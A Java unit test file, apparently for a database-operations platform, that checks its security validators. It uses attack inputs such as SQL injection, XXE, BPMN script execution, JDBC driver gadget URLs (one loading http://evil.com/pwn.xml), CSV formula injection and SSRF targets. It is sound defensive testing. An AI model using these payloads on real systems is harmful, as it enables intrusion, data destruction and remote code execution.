package com.wmdb;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.wmdb.config.TenantContextHolder;
import com.wmdb.config.TenantInterceptor;
import com.wmdb.exception.BusinessException;
import com.wmdb.model.DbInstance;
import com.wmdb.model.SysUser;
import com.wmdb.security.DbCredentialCrypto;
import com.wmdb.security.JdbcUrlSecurityValidator;
import com.wmdb.security.JwtBlacklistService;
import com.wmdb.security.JwtTokenResolver;
import com.wmdb.security.OpenApiInterceptor;
import com.wmdb.security.OpenApiProperties;
import com.wmdb.security.OutboundUrlValidator;
import com.wmdb.security.SmUtils;
import com.wmdb.service.AuditService;
import com.wmdb.service.AuthService;
import com.wmdb.service.DbInstanceService;
import com.wmdb.service.SqlQueryService;
import com.wmdb.service.StorageService;
import com.wmdb.service.TargetDataSourceManager;
import com.wmdb.service.WorkflowService;
import com.wmdb.utils.BoundedTtlCache;
import com.wmdb.utils.SqlSplitUtils;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.springframework.mock.env.MockEnvironment;
import org.springframework.mock.web.MockHttpServletRequest;
import org.springframework.mock.web.MockHttpServletResponse;
import org.springframework.security.authentication.UsernamePasswordAuthenticationToken;
import org.springframework.security.core.context.SecurityContextHolder;

import java.util.Collections;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.atomic.AtomicReference;

import static org.junit.jupiter.api.Assertions.*;

/**
 * 离线安全与性能核心单元回归测试（零数据库 / 零外部依赖，覆盖 S3/S4/S5/S7/S8/S9/S15）
 */
public class SecurityAndPerfUnitTest {

    @AfterEach
    void cleanupTenantContext() {
        TenantContextHolder.clear();
        SecurityContextHolder.clearContext();
    }

    // =========================================================================
    // S5: SqlSplitUtils 词法拆分防注释引号脱同步
    // =========================================================================

    @Test
    void testSqlSplitHandlesCommentQuotesAndEscapes() {
        List<String> blockCommentSmuggle = SqlSplitUtils.split("SELECT 1 /* ' */ ; DROP TABLE users;");
        assertEquals(2, blockCommentSmuggle.size(), "Block comment quote must not hide statement boundary");
        assertTrue(blockCommentSmuggle.get(1).toUpperCase().startsWith("DROP TABLE"));

        List<String> hashCommentSmuggle = SqlSplitUtils.split("SELECT 1 # ' \n; DROP TABLE users;");
        assertEquals(2, hashCommentSmuggle.size(), "MySQL # comment quote must not hide statement boundary");

        List<String> dashCommentSmuggle = SqlSplitUtils.split("SELECT 1 -- ' \n; DROP TABLE users;");
        assertEquals(2, dashCommentSmuggle.size(), "SQL -- comment quote must not hide statement boundary");

        List<String> escapedQuotes = SqlSplitUtils.split("SELECT 'it\\'s ; fine', 'doubled '' ; quote', `col;name` FROM t;");
        assertEquals(1, escapedQuotes.size(), "Semicolons inside properly quoted/escaped strings must stay 1 statement");
    }

    // =========================================================================
    // S5: SqlQueryService Fail-Closed 只读 Druid AST 校验
    // =========================================================================

    @Test
    void testReadOnlySqlValidationAllowsLegitAndBlocksAttacks() {
        // 合法只读语句
        assertDoesNotThrow(() -> SqlQueryService.validateReadOnlySql("SELECT id, name FROM users WHERE id = 1", false));
        assertDoesNotThrow(() -> SqlQueryService.validateReadOnlySql("WITH cte AS (SELECT 1 AS x) SELECT * FROM cte", false));
        assertDoesNotThrow(() -> SqlQueryService.validateReadOnlySql("SHOW TABLES", false));
        assertDoesNotThrow(() -> SqlQueryService.validateReadOnlySql("DESC users", false));
        assertDoesNotThrow(() -> SqlQueryService.validateReadOnlySql("EXPLAIN SELECT * FROM users WHERE id = 1", true));

        // 恶意绕过尝试一律拦截
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("SELECT 1 /* ' */ ; DROP TABLE users;", false));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("SELECT 1 /*!50000 ; DROP TABLE users */", false));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("EXPLAIN ANALYZE SELECT 1", true));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("EXPLAIN DELETE FROM users WHERE id = 1", true));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("SELECT 1 INTO OUTFILE '/tmp/pwned'", false));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("SELECT * FROM users WHERE id = 1 FOR UPDATE", false));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("SELECT 1 UNION SELECT id FROM users FOR UPDATE", false));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("UPDATE users SET role='ADMIN'", false));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("DELETE FROM users", false));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("THIS IS NOT VALID SQL @@@ ###", false),
                "Unparseable SQL must fail closed");
    }

    // =========================================================================
    // S3: OpenApiInterceptor 强签名、时间窗、防重放与客户端绑定
    // =========================================================================

    @Test
    void testOpenApiInterceptorAuthAndReplayProtection() throws Exception {
        OpenApiProperties props = new OpenApiProperties();
        OpenApiProperties.ClientConfig client = new OpenApiProperties.ClientConfig();
        client.setSecretKey("super-strong-openapi-secret-2026");
        client.setTenantId("tenant-acme");
        client.setPrincipal("ci-bot-acme");
        client.setEnabled(true);
        Map<String, OpenApiProperties.ClientConfig> clients = new HashMap<>();
        clients.put("ak_acme_01", client);
        props.setClients(clients);

        OpenApiInterceptor interceptor = new OpenApiInterceptor(props);

        String ts = String.valueOf(System.currentTimeMillis());
        String nonce = "nonce-1234567890";
        String method = "POST";
        String uri = "/api/v1/openapi/tickets";
        String query = "env=prod";
        String payload = OpenApiInterceptor.buildCanonicalPayload(method, uri, query, ts, nonce);
        String validSig = OpenApiInterceptor.hmacSha256Hex("super-strong-openapi-secret-2026", payload);

        // 1. 合法签名应放行并绑定租户和主体
        MockHttpServletRequest validReq = new MockHttpServletRequest(method, uri);
        validReq.setQueryString(query);
        validReq.addHeader("X-Access-Key", "ak_acme_01");
        validReq.addHeader("X-Timestamp", ts);
        validReq.addHeader("X-Nonce", nonce);
        validReq.addHeader("X-Signature", validSig);
        MockHttpServletResponse validResp = new MockHttpServletResponse();

        assertTrue(interceptor.preHandle(validReq, validResp, new Object()));
        assertEquals("tenant-acme", validReq.getAttribute(OpenApiInterceptor.ATTR_TENANT_ID));
        assertEquals("ci-bot-acme", validReq.getAttribute(OpenApiInterceptor.ATTR_PRINCIPAL));
        assertEquals("tenant-acme", TenantContextHolder.getTenantId());
        interceptor.afterCompletion(validReq, validResp, new Object(), null);
        assertEquals("1", TenantContextHolder.getTenantId(), "TenantContextHolder must be cleared back to default in afterCompletion");

        // 2. 相同 Nonce 重放必须拦截
        MockHttpServletResponse replayResp = new MockHttpServletResponse();
        assertFalse(interceptor.preHandle(validReq, replayResp, new Object()));
        assertEquals(401, replayResp.getStatus());

        // 3. 未知 AccessKey 必须拦截（禁止确定性伪造 Secret）
        String unknownAk = "evil_attacker_ak";
        String forgedSecret = "wmdb-secret-key-for-" + unknownAk;
        String forgedSig = OpenApiInterceptor.hmacSha256Hex(forgedSecret,
                OpenApiInterceptor.buildCanonicalPayload(method, uri, query, ts, "nonce-forged-1234"));
        MockHttpServletRequest unknownReq = new MockHttpServletRequest(method, uri);
        unknownReq.setQueryString(query);
        unknownReq.addHeader("X-Access-Key", unknownAk);
        unknownReq.addHeader("X-Timestamp", ts);
        unknownReq.addHeader("X-Nonce", "nonce-forged-1234");
        unknownReq.addHeader("X-Signature", forgedSig);
        MockHttpServletResponse unknownResp = new MockHttpServletResponse();
        assertFalse(interceptor.preHandle(unknownReq, unknownResp, new Object()));
        assertEquals(401, unknownResp.getStatus());

        // 4. 过期时间戳（>5 分钟）必须拦截
        String expiredTs = String.valueOf(System.currentTimeMillis() - 10 * 60 * 1000L);
        String expiredSig = OpenApiInterceptor.hmacSha256Hex("super-strong-openapi-secret-2026",
                OpenApiInterceptor.buildCanonicalPayload(method, uri, query, expiredTs, "nonce-expired-1234"));
        MockHttpServletRequest expiredReq = new MockHttpServletRequest(method, uri);
        expiredReq.setQueryString(query);
        expiredReq.addHeader("X-Access-Key", "ak_acme_01");
        expiredReq.addHeader("X-Timestamp", expiredTs);
        expiredReq.addHeader("X-Nonce", "nonce-expired-1234");
        expiredReq.addHeader("X-Signature", expiredSig);
        MockHttpServletResponse expiredResp = new MockHttpServletResponse();
        assertFalse(interceptor.preHandle(expiredReq, expiredResp, new Object()));
        assertEquals(401, expiredResp.getStatus());

        // 5. 错误签名必须拦截
        MockHttpServletRequest badSigReq = new MockHttpServletRequest(method, uri);
        badSigReq.setQueryString(query);
        badSigReq.addHeader("X-Access-Key", "ak_acme_01");
        badSigReq.addHeader("X-Timestamp", ts);
        badSigReq.addHeader("X-Nonce", "nonce-badsig-1234");
        badSigReq.addHeader("X-Signature", "0000000000000000");
        MockHttpServletResponse badSigResp = new MockHttpServletResponse();
        assertFalse(interceptor.preHandle(badSigReq, badSigResp, new Object()));
        assertEquals(401, badSigResp.getStatus());
    }

    // =========================================================================
    // S4: DbCredentialCrypto AES-256-GCM + 历史密文兼容 + DbInstance WRITE_ONLY
    // =========================================================================

    @Test
    void testDbCredentialCryptoAndPasswordWriteOnly() throws Exception {
        String key = "UnitTestStrongEncryptionKey_2026!@#";
        DbCredentialCrypto crypto = DbCredentialCrypto.forKey(key);

        String enc1 = crypto.encrypt("MySuperSecretDbPass!1");
        String enc2 = crypto.encrypt("MySuperSecretDbPass!1");
        assertTrue(enc1.startsWith(DbCredentialCrypto.GCM_PREFIX));
        assertNotEquals(enc1, enc2, "AES-GCM must generate a fresh random IV per encryption");
        assertEquals("MySuperSecretDbPass!1", crypto.decrypt(enc1));
        assertEquals("MySuperSecretDbPass!1", crypto.decrypt(enc2));

        // 历史 SM4 密文向后兼容解密
        String legacySm4 = SmUtils.sm4Encrypt("LegacyDbPass999", key);
        assertEquals("LegacyDbPass999", crypto.decrypt(legacySm4));
        assertEquals("LegacyDbPass999", crypto.decrypt("SM4:" + legacySm4));

        // DbInstance.passwordCipher 绝不可被序列化到 GET 响应中，但可从 POST/PUT 反序列化
        ObjectMapper om = new ObjectMapper();
        DbInstance inst = DbInstance.builder()
                .id(1L)
                .name("prod-db")
                .passwordCipher(enc1)
                .build();
        String json = om.writeValueAsString(inst);
        assertFalse(json.contains("passwordCipher"), "passwordCipher must NOT be serialized in JSON responses");
        assertFalse(json.contains(enc1), "Ciphertext must NOT appear in serialized JSON");

        DbInstance deserialized = om.readValue("{\"name\":\"prod-db\",\"passwordCipher\":\"incoming-pass\"}", DbInstance.class);
        assertEquals("incoming-pass", deserialized.getPasswordCipher(), "passwordCipher must still deserialize on write");
    }

    // =========================================================================
    // S5: JdbcUrlSecurityValidator 参数注入与数据库名校验
    // =========================================================================

    @Test
    void testJdbcUrlSecurityValidator() {
        String built = JdbcUrlSecurityValidator.buildSafeJdbcUrl("mysql", "10.0.1.5", 3306, "app_db_01");
        assertTrue(built.contains("allowLoadLocalInfile=false"));
        assertTrue(built.contains("autoDeserialize=false"));
        assertTrue(built.contains("allowMultiQueries=false"));

        // 即使历史 URL 带 allowMultiQueries=true，也必须被覆写为 false
        String sanitized = JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "mysql",
                "jdbc:mysql://10.0.1.5:3306/app_db?allowMultiQueries=true&allowLoadLocalInfile=true&autoDeserialize=true&useSSL=false"
        );
        assertTrue(sanitized.contains("allowMultiQueries=false"));
        assertTrue(sanitized.contains("allowLoadLocalInfile=false"));
        assertTrue(sanitized.contains("autoDeserialize=false"));
        assertFalse(sanitized.contains("allowMultiQueries=true"));

        // 高危驱动参数拦截
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "mysql", "jdbc:mysql://10.0.1.5:3306/db?queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor"));
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "postgresql", "jdbc:postgresql://10.0.1.5:5432/db?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext"));
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "mysql", "jdbc:mysql://10.0.1.5:3306/db?init=DROP TABLE users"));
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.validateDbName("test; DROP TABLE users; --"));
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.validateDbType("h2"));
    }

    // =========================================================================
    // S8: OutboundUrlValidator SSRF 防护
    // =========================================================================

    @Test
    void testOutboundUrlValidatorBlocksSsrfTargets() {
        OutboundUrlValidator validator = new OutboundUrlValidator(false, false);

        assertNotNull(validator.validate("http://example.com/webhook", false), "Plain HTTP must be rejected by default");
        assertNotNull(validator.validate("https://127.0.0.1/admin", false), "Loopback IPv4 must be blocked");
        assertNotNull(validator.validate("https://localhost:8080/api", false), "localhost must be blocked");
        assertNotNull(validator.validate("https://169.254.169.254/latest/meta-data/", false), "Cloud metadata IP must be blocked");
        assertNotNull(validator.validate("https://10.0.0.1/internal", false), "RFC1918 10/8 must be blocked");
        assertNotNull(validator.validate("https://172.16.5.4/internal", false), "RFC1918 172.16/12 must be blocked");
        assertNotNull(validator.validate("https://192.168.1.1/router", false), "RFC1918 192.168/16 must be blocked");
        assertNotNull(validator.validate("https://0.0.0.0/", false), "0.0.0.0 must be blocked");
        assertNotNull(validator.validate("https://[::1]/", false), "IPv6 loopback must be blocked");
        assertNotNull(validator.validate("https://user:pass@1.1.1.1/", false), "Userinfo in URL must be blocked");

        // 公网 IPv4 (1.1.1.1) 通过校验（无需外网 DNS）
        assertNull(validator.validate("https://1.1.1.1/webhook", false));
    }

    // =========================================================================
    // S9: WorkflowService BPMN XXE / RCE 校验、StorageService 文件名净化、AuditService CSV 净化
    // =========================================================================

    @Test
    void testWorkflowBpmnXmlSecurityValidation() {
        WorkflowService wf = new WorkflowService();
        wf.getPresetTemplates().forEach(tpl ->
                assertDoesNotThrow(() -> WorkflowService.validateBpmnXml(tpl.getBpmnXml()),
                        "Preset template should pass validation: " + tpl.getId()));

        // XXE 拒绝
        String xxeXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL">
                  <bpmn2:process id="p1"><bpmn2:startEvent id="s1" name="&xxe;"/></bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(xxeXml));

        // scriptTask 拒绝
        String scriptTaskXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL">
                  <bpmn2:process id="p1">
                    <bpmn2:scriptTask id="st1" scriptFormat="groovy"><bpmn2:script>Runtime.getRuntime().exec("id")</bpmn2:script></bpmn2:scriptTask>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(scriptTaskXml));

        // flowable:class / delegateExpression / expression 拒绝
        String classExecXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL" xmlns:flowable="http://flowable.org/bpmn">
                  <bpmn2:process id="p1">
                    <bpmn2:serviceTask id="t1" flowable:class="com.evil.ExploitDelegate"/>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(classExecXml));

        String delegateExprXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL" xmlns:activiti="http://activiti.org/bpmn">
                  <bpmn2:process id="p1">
                    <bpmn2:serviceTask id="t1" activiti:delegateExpression="${''.getClass().forName('java.lang.Runtime')}"/>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(delegateExprXml));

        // executionListener 拒绝
        String listenerXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL" xmlns:flowable="http://flowable.org/bpmn">
                  <bpmn2:process id="p1">
                    <bpmn2:startEvent id="s1">
                      <bpmn2:extensionElements>
                        <flowable:executionListener event="start" expression="${1+1}"/>
                      </bpmn2:extensionElements>
                    </bpmn2:startEvent>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(listenerXml));
    }

    @Test
    void testStorageFilenameSanitization() {
        assertEquals("passwd.sql", StorageService.sanitizeFilename("../../etc/passwd.sql"));
        assertEquals("init_db.sql", StorageService.sanitizeFilename("C:\\Users\\evil\\..\\init_db.sql"));
        assertEquals("flow.bpmn", StorageService.sanitizeFilename("flow.bpmn"));
        assertThrows(BusinessException.class, () -> StorageService.sanitizeFilename("shell.jsp"));
        assertThrows(BusinessException.class, () -> StorageService.sanitizeFilename("payload.exe"));
        assertThrows(BusinessException.class, () -> StorageService.sanitizeFilename("noextension"));
        assertThrows(BusinessException.class, () -> StorageService.sanitizeFilename("foo..bar.sql"));
    }

    @Test
    void testAuditCsvFormulaInjectionSanitization() {
        assertEquals("\"'=CMD|' /C calc'!A0\"", AuditService.sanitizeCsvCell("=CMD|' /C calc'!A0"));
        assertEquals("\"'+1+1\"", AuditService.sanitizeCsvCell("+1+1"));
        assertEquals("\"'-2+3\"", AuditService.sanitizeCsvCell("-2+3"));
        assertEquals("\"'@SUM(1+1)\"", AuditService.sanitizeCsvCell("@SUM(1+1)"));
        assertEquals("\"' =HYPERLINK(\"\"http://evil\"\")\"", AuditService.sanitizeCsvCell(" =HYPERLINK(\"http://evil\")"));
        assertEquals("\"SELECT \"\"a\"\" FROM t\"", AuditService.sanitizeCsvCell("SELECT \"a\" FROM t"));
        assertEquals("\"\"", AuditService.sanitizeCsvCell(null));
    }

    // =========================================================================
    // S15: BoundedTtlCache 有界容量淘汰 + TTL 过期 + 原子 putIfAbsent
    // =========================================================================

    @Test
    void testBoundedTtlCacheCapacityAndExpiration() throws Exception {
        BoundedTtlCache<String, String> cache = new BoundedTtlCache<>(3, 5_000L);
        cache.put("k1", "v1");
        cache.put("k2", "v2");
        cache.put("k3", "v3");
        // 访问 k1 使其成为最近使用
        assertEquals("v1", cache.get("k1"));
        // 写入 k4 应淘汰最久未使用的 k2
        cache.put("k4", "v4");
        assertTrue(cache.size() <= 3);
        assertNull(cache.get("k2"), "LRU eldest entry k2 should be evicted");
        assertEquals("v1", cache.get("k1"));
        assertEquals("v4", cache.get("k4"));

        // 原子 putIfAbsent 与短 TTL 过期
        assertTrue(cache.putIfAbsent("nonce-1", "used", 40L));
        assertFalse(cache.putIfAbsent("nonce-1", "used", 40L), "Active key must reject second putIfAbsent");
        Thread.sleep(60L);
        assertNull(cache.get("nonce-1"), "Expired entry must return null");
        assertTrue(cache.putIfAbsent("nonce-1", "reused", 5_000L), "Expired key may be re-inserted");
    }

    // =========================================================================
    // S7: TenantInterceptor 绑定认证主体租户、拒绝非超管伪造 X-Tenant-Id 与 afterCompletion 清理
    // =========================================================================

    @Test
    void testTenantInterceptorRejectsSpoofedHeaderAndCleansUpAfterCompletion() {
        TenantInterceptor interceptor = new TenantInterceptor();
        MockHttpServletResponse resp = new MockHttpServletResponse();

        // 1. 普通 DEV 用户携带伪造 X-Tenant-Id: tenant-victim 必须被忽略，仍绑定自身租户
        SysUser devUser = new SysUser();
        devUser.setUsername("dev_alice");
        devUser.setRole("DEV");
        devUser.setTenantId("tenant-alice");
        UsernamePasswordAuthenticationToken devAuth =
                new UsernamePasswordAuthenticationToken("dev_alice", null, Collections.emptyList());
        devAuth.setDetails(new JwtTokenResolver.ResolvedPrincipal(
                "dev_alice", "dev_alice", "dev_alice", "LOCAL", "DEV", "jti-1", null, null, devUser));
        SecurityContextHolder.getContext().setAuthentication(devAuth);

        MockHttpServletRequest spoofReq = new MockHttpServletRequest("GET", "/api/v1/tickets");
        spoofReq.addHeader("X-Tenant-Id", "tenant-victim");
        interceptor.preHandle(spoofReq, resp, new Object());
        assertEquals("tenant-alice", TenantContextHolder.getTenantId(), "DEV must not spoof another tenant");
        interceptor.afterCompletion(spoofReq, resp, new Object(), new RuntimeException("simulated controller error"));
        assertEquals("1", TenantContextHolder.getTenantId(), "afterCompletion must clear ThreadLocal even on exception");

        // 2. P0 安全基线：默认关闭跨租户请求头切换时，ADMIN 携带 X-Tenant-Id 亦必须被忽略
        SysUser adminUser = new SysUser();
        adminUser.setUsername("sys_admin");
        adminUser.setRole("ADMIN");
        adminUser.setTenantId("1");
        UsernamePasswordAuthenticationToken adminAuth =
                new UsernamePasswordAuthenticationToken("sys_admin", null, Collections.emptyList());
        adminAuth.setDetails(new JwtTokenResolver.ResolvedPrincipal(
                "sys_admin", "sys_admin", "sys_admin", "LOCAL", "ADMIN", "jti-2", null, null, adminUser));
        SecurityContextHolder.getContext().setAuthentication(adminAuth);

        MockHttpServletRequest adminReq = new MockHttpServletRequest("GET", "/api/v1/tickets");
        adminReq.addHeader("X-Tenant-Id", "tenant-other");
        interceptor.preHandle(adminReq, resp, new Object());
        assertEquals("1", TenantContextHolder.getTenantId(), "X-Tenant-Id must be ignored by default");
        interceptor.afterCompletion(adminReq, resp, new Object(), null);

        // 3. 仅显式开启 allowAdminTenantHeaderSwitch=true 且身份为 SUPER_ADMIN 时允许按合法格式切换租户
        adminUser.setRole("SUPER_ADMIN");
        interceptor.setAllowAdminTenantHeaderSwitch(true);
        interceptor.preHandle(adminReq, resp, new Object());
        assertEquals("tenant-other", TenantContextHolder.getTenantId());
        interceptor.afterCompletion(adminReq, resp, new Object(), null);
        assertEquals("1", TenantContextHolder.getTenantId());
    }

    // =========================================================================
    // S4: 生产环境缺失强密钥时启动 Fail-Fast 校验
    // =========================================================================

    @Test
    void testDbCredentialCryptoFailsFastInProductionWithoutKey() {
        MockEnvironment prodEnv = new MockEnvironment();
        prodEnv.setActiveProfiles("prod");
        DbCredentialCrypto prodCrypto = new DbCredentialCrypto(prodEnv);
        assertThrows(IllegalStateException.class, prodCrypto::initAndValidate,
                "Production profile must fail fast when WMDB_DB_AES_KEY is not configured");
    }

    // =========================================================================
    // BC1: SM2 Fail-Closed 解密与动态配置开关
    // =========================================================================

    @Test
    void testSm2FailClosedDecryptionAndCryptoConfig() {
        String devPriv = "3ff785ed8c545e64fe89877c5d095c4b5c7f9b07553239f63b7f202361a01cb4";
        String devPub = "04fea943c0bb2c03cefbf0e26eab00b5c7266c3fb7f47e8e80401a2b614315f2b89b0ba40eea69d3322e9942b317a7ecf8415ed7c73b026c02e3f568f0acdcc94e";
        try {
            SmUtils.configureSm2(devPriv, devPub);
            assertTrue(SmUtils.isSm2Enabled());
            assertEquals(devPub, SmUtils.getSm2PublicKey());

            // 明文密码直接放行
            assertEquals("PlainPass#2026", AuthService.resolvePlainPassword("PlainPass#2026"));

            // 合法 SM2 密文正确解密
            String validCipher = SmUtils.sm2Encrypt("Secret#2026");
            assertTrue(SmUtils.isLikelySm2Cipher(validCipher));
            assertEquals("Secret#2026", AuthService.resolvePlainPassword(validCipher));

            // 损坏或密钥不匹配的 SM2 密文必须 fail-closed 抛错，绝不回退原始密文
            String corruptedCipher = "04" + "a".repeat(200);
            assertThrows(BusinessException.class, () -> AuthService.resolvePlainPassword(corruptedCipher),
                    "Corrupted SM2 ciphertext must fail closed and never fall back to raw ciphertext");

            // 生产环境未配置独立密钥禁用 SM2 后，isSm2Enabled=false 且携带 SM2 密文必须 fail-closed
            SmUtils.disableDefaultSm2ForProduction();
            assertFalse(SmUtils.isSm2Enabled());
            assertEquals("", SmUtils.getSm2PublicKey());
            assertThrows(BusinessException.class, () -> AuthService.resolvePlainPassword(validCipher),
                    "Incoming SM2 ciphertext while SM2 is disabled must fail closed");
            assertEquals("PlainPass#2026", AuthService.resolvePlainPassword("PlainPass#2026"));
        } finally {
            SmUtils.configureSm2(devPriv, devPub);
        }
    }

    // =========================================================================
    // BC2: Flowable 7 BPMN 严格白名单与安全条件表达式语法校验
    // =========================================================================

    @Test
    void testWorkflowBpmnStrictAllowlistAndSafeConditions() {
        // 合法安全条件表达式应通过
        String validCondXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
                                   xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL">
                  <bpmn2:process id="p_safe" isExecutable="true">
                    <bpmn2:startEvent id="s1"/>
                    <bpmn2:exclusiveGateway id="g1"/>
                    <bpmn2:userTask id="u1" name="DBA Approval"/>
                    <bpmn2:endEvent id="e1"/>
                    <bpmn2:sequenceFlow id="f1" sourceRef="s1" targetRef="g1"/>
                    <bpmn2:sequenceFlow id="f2" sourceRef="g1" targetRef="u1">
                      <bpmn2:conditionExpression xsi:type="tFormalExpression"><![CDATA[${riskScore >= 80 && (env == 'PROD' || ticketType == 'DDL')}]]></bpmn2:conditionExpression>
                    </bpmn2:sequenceFlow>
                    <bpmn2:sequenceFlow id="f3" sourceRef="u1" targetRef="e1"/>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertDoesNotThrow(() -> WorkflowService.validateBpmnXml(validCondXml));

        // serviceTask flowable:type="shell" 必须被拒绝
        String shellTaskXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL" xmlns:flowable="http://flowable.org/bpmn">
                  <bpmn2:process id="p_shell">
                    <bpmn2:serviceTask id="t_shell" flowable:type="shell">
                      <bpmn2:extensionElements>
                        <flowable:field name="command" stringValue="id"/>
                      </bpmn2:extensionElements>
                    </bpmn2:serviceTask>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(shellTaskXml));

        // conditionExpression 中调用 Spring Bean (${jdbcTemplate...}) 必须被拒绝
        String springBeanExprXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
                                   xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL">
                  <bpmn2:process id="p_bean">
                    <bpmn2:sequenceFlow id="f1" sourceRef="g1" targetRef="u1">
                      <bpmn2:conditionExpression xsi:type="tFormalExpression">${jdbcTemplate.execute('DROP TABLE sys_user')}</bpmn2:conditionExpression>
                    </bpmn2:sequenceFlow>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(springBeanExprXml));

        String springBeanPropXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
                                   xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL">
                  <bpmn2:process id="p_bean_prop">
                    <bpmn2:sequenceFlow id="f1" sourceRef="g1" targetRef="u1">
                      <bpmn2:conditionExpression xsi:type="tFormalExpression">${jdbcTemplate.dataSource != null}</bpmn2:conditionExpression>
                    </bpmn2:sequenceFlow>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(springBeanPropXml));

        // 属性值藏匿 JUEL 表达式必须被拒绝
        String attrExprXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL">
                  <bpmn2:process id="p_attr">
                    <bpmn2:userTask id="u1" name="${1+1}"/>
                  </bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(attrExprXml));

        // 其他可执行节点 sendTask / callActivity / businessRuleTask 必须被拒绝
        String sendTaskXml = """
                <?xml version="1.0" encoding="UTF-8"?>
                <bpmn2:definitions xmlns:bpmn2="http://www.omg.org/spec/BPMN/20100524/MODEL">
                  <bpmn2:process id="p_send"><bpmn2:sendTask id="st1"/></bpmn2:process>
                </bpmn2:definitions>
                """;
        assertThrows(BusinessException.class, () -> WorkflowService.validateBpmnXml(sendTaskXml));
    }

    // =========================================================================
    // BC3: JdbcUrlSecurityValidator 白名单、编码绕过、主机元组与 PG sslfactory 拦截
    // =========================================================================

    @Test
    void testJdbcUrlSecurityValidatorAllowlistAndBypasses() {
        // URL 编码参数名绕过 query%49nterceptors 必须被拦截
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "mysql", "jdbc:mysql://10.0.1.5:3306/db?query%49nterceptors=com.evil.Exploit"));

        // MySQL 主机元组语法 (host=...,queryInterceptors=...) 必须被拦截
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "mysql", "jdbc:mysql://(host=10.0.1.5,port=3306,queryInterceptors=com.evil.Exploit)/db"));

        // PostgreSQL sslfactory / sslfactoryarg / sslpasswordcallback / loggerFile 必须被拦截
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "postgresql", "jdbc:postgresql://10.0.1.5:5432/db?sslfactory=org.springframework.context.support.ClassPathXmlApplicationContext"));
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "postgresql", "jdbc:postgresql://10.0.1.5:5432/db?sslfactoryarg=http://evil.com/pwn.xml"));
